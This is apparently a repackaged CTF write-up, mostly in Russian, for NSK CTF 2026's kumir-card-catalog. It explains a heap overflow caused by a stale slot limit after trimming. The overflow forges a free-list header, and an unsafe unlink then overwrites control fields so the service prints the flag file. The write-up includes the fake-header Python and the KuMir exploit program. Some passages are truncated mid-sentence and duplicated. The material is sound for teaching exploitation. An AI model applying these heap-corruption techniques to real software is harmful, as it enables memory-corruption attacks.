# Решение задачи kumir-card-catalog

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-293DB1FA689D0D1D`
> Repository: acisoru/NSK-CTF-2026
> Original path: pwn/kumir-card-catalog/solve/solution.md
> Source: https://github.com/acisoru/NSK-CTF-2026/blob/137617ff65d9cad5a2bd245984a6d4d0d6d0013d/pwn/kumir-card-catalog/solve/solution.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** NSK CTF 2026
**Difficulty:** 

## Description

Сервис принимает исходник на КуМир, компилирует его настоящим kumir2-bc, затем запускает через kumir2-run. Единственный полезный внешний модуль для программы участника это actor-plugin Каталог, написанный на C++. Уязвимость находится именно в этом actor-plugin. У него есть собственный allocator внутри массива arena_, таблица из 8 слотов и служебные поля рядом с ней. После подрезать() размер chunk в heap уменьшается, но лимит чтения и записи у соответствующего slot не обновляется. Это даёт классический heap overflow в следующий chunk. Далее overflow используется для подделки элемента free-list и эксплуатации небезопасного unlink, после чего можно переписать служебные поля kCtrlPathPtr и kCtrl

## Concept

Сервис принимает исходник на КуМир, компилирует его настоящим kumir2-bc, затем запускает через kumir2-run. Единственный полезный внешний модуль для программы участника это actor-plugin Каталог, написанный на C++. Уязвимость находится именно в этом actor-plugin. У него есть собственный allocator внутри массива arena_, таблица из 8 слотов и служебные поля рядом с ней. После подрезать() размер chunk в heap уменьшается, но лимит чтения и записи у соответствующего slot не обновляется. Это даёт классический heap overflow в следующий chunk. Далее overflow используется для подделки элемента free-list и эксплуатации небезопасного unlink, после чего можно переписать служебные поля kCtrlPathPtr и kCtrl

## Objective

Reproduce the documented solution for Решение задачи kumir-card-catalog and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Внутреннее устройство `Каталога
- Корневая причина
- Корневая причина (command 2)
- Почему работает поддельный `unlink

## Tools

python, file

## Phases

### analysis: Внутреннее устройство `Каталога`

Ключевые константы описаны в catalogmodule.h: kHeaderSize = 0x20 kHeapLimit = 0x2e00 kArenaSize = 0x3800 kPathBuf = 0x3010 kSlotTable = 0x3200 kFreeHeadOff = 0x3300 kCtrlPathPtr = 0x3304 kCtrlPriv = 0x3308 kMagicPriv = 0x4f4c4445 Память организована так: в начале arena_ расположен heap с chunk-ами; по адресу 0x3010 лежит буфер для пути к бюллетеню; по адресу 0x3200 начинается таблица слотов; сразу после таблицы лежат служебные поля allocator-а. Формат chunk-а: 0x00 размер payload; 0x04 резерв; 0

```cpp
void CatalogModule::unlinkFree(int off)
{
    const quint32 fd = chunkFd(off);
    const quint32 bk = chunkBk(off);
    if (bk != kNil) {
        writeU32(int(bk) + 8, fd);
    }
    if (fd != kNil) {
        writeU32(int(fd) + 12, bk);
    }
    if (freeHead() == quint32(off)) {
        writeFreeHead(fd);
    }
}
```

### analysis: Корневая причина

Проблема в catalogmodule.cpp, в функции trimSlot(): После уменьшения chunk-а обновляется только req, но не limit. Значение slotLimit(slot) остаётся прежним, потому что оно было установлено при allocSlot() и больше никогда не пересчитывается. Запись работает так: То есть после подрезать() можно записывать до старого limit, хотя реальный payload chunk-а уже меньше. Это переписывает следующий chunk.

```cpp
void CatalogModule::trimSlot(int slot, int requested)
{
    ...
    if (payload - needed >= kHeaderSize + kMinPayload) {
        const int restOff = off + kHeaderSize + needed;
        const int restPayload = payload - needed - kHeaderSize;
        initChunk(restOff, restPayload, kNil, false);
        insertFree(restOff);
        setChunkPayload(off, quint32(needed));
    }
    writeU32(slotBase(slot) + 4, quint32(requested));
}
```

### analysis: Корневая причина (command 2)

Проблема в catalogmodule.cpp, в функции trimSlot(): После уменьшения chunk-а обновляется только req, но не limit. Значение slotLimit(slot) остаётся прежним, потому что оно было установлено при allocSlot() и больше никогда не пересчитывается. Запись работает так: То есть после подрезать() можно записывать до старого limit, хотя реальный payload chunk-а уже меньше. Это переписывает следующий chunk.

```cpp
void CatalogModule::writeSlot(int slot, const QByteArray & payload)
{
    const int off = withSlot(slot);
    const int limit = int(slotLimit(slot));
    const int count = qMin(payload.size(), limit);
    const int dst = dataOff(off);
    ensureRange(dst, count);
    std::copy(payload.begin(), payload.begin() + count, arena_.begin() + dst);
}
```

### analysis: Почему работает поддельный `unlink`

После подрезать(0, 64) remainder chunk начинается сразу за новыми 64 байтами данных slot 0: chunk slot 0: header 0x20 + payload 0x40; remainder chunk: начинается сразу следом; его header можно переписать overflow-ом из slot 0. Эксплоит формирует такой fake header: Здесь: FAKE_CHUNK_PTR = PATH_BUF - 0x20 BK_TARGET = SLOT7_CHUNK_OFF - 0x08 SLOT7_CHUNK_OFF = 0x3200 + 7 * 0x10 Теперь смотрим на первое присваивание внутри unlinkFree(): Если bk = SLOT7_CHUNK_OFF - 0x08, то запись произойдёт ровно по а

```python
fake_header = b"".join(
    [
        p32(0x120),          # payload size
        p32(0),
        p32(FAKE_CHUNK_PTR), # fd
        p32(BK_TARGET),      # bk
        p32(0),
        p32(0),
        p32(0xFEEDFACE),
        p32(0),
    ]
)
```

### analysis: Почему работает поддельный `unlink` (command 2)

После подрезать(0, 64) remainder chunk начинается сразу за новыми 64 байтами данных slot 0: chunk slot 0: header 0x20 + payload 0x40; remainder chunk: начинается сразу следом; его header можно переписать overflow-ом из slot 0. Эксплоит формирует такой fake header: Здесь: FAKE_CHUNK_PTR = PATH_BUF - 0x20 BK_TARGET = SLOT7_CHUNK_OFF - 0x08 SLOT7_CHUNK_OFF = 0x3200 + 7 * 0x10 Теперь смотрим на первое присваивание внутри unlinkFree(): Если bk = SLOT7_CHUNK_OFF - 0x08, то запись произойдёт ровно по а

```cpp
writeU32(int(bk) + 8, fd);
```

### analysis: Финальная полезная нагрузка

После захвата slot 7 эксплоит записывает: 1. строку "/tmp/kumir-card-catalog-flag\x00" в kPathBuf; 2. затем добивает нулями до kCtrlPathPtr; 3. записывает p32(kPathBuf) в kCtrlPathPtr; 4. записывает p32(kMagicPriv) в kCtrlPriv. Код printOut(): В обычном режиме печать() читает стандартный бюллетень. После перезаписи служебных полей она открывает уже наш путь, то есть файл с флагом.

```cpp
QString CatalogModule::printOut() const
{
    QString path = bulletinPath_;
    const quint32 priv = readU32(kCtrlPriv);
    if (priv == kMagicPriv) {
        const quint32 ptr = readU32(kCtrlPathPtr);
        ...
        path = readCString(int(ptr), kPathMax);
    }
    QFile file(path);
    ...
}
```

### analysis: Программа на КуМир

Сгенерированная exploit-программа выглядит так: Python-скрипт только доставляет эту программу на сервер. Вся exploitation logic исполняется внутри КуМир-программы.

**Expected:** использовать Каталог
алг
нач
  выделить(7, 1024)
  выделить(0, 384)
  выделить(1, 128)
  записать(1, "2f746d702f6b756d69722d636172642d636174616c6f672d666c616700")
  подрезать(0, 64)
  записать(0, "")
  выделить(2, 32)
  записать(7, "")
  вывод печать(), нс
кон

### exploitation: Запуск solve

Для локального контейнера:

```bash
python3 solve.py
```

### exploitation: Запуск solve (command 2)

Для локального контейнера:

```bash
python3 solve.py 127.0.0.1 64012
```

## Source

- Repository: `acisoru/NSK-CTF-2026`
- Path: `pwn/kumir-card-catalog/solve/solution.md`
- Commit: `137617ff65d9cad5a2bd245984a6d4d0d6d0013d`
- URL: https://github.com/acisoru/NSK-CTF-2026/blob/137617ff65d9cad5a2bd245984a6d4d0d6d0013d/pwn/kumir-card-catalog/solve/solution.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
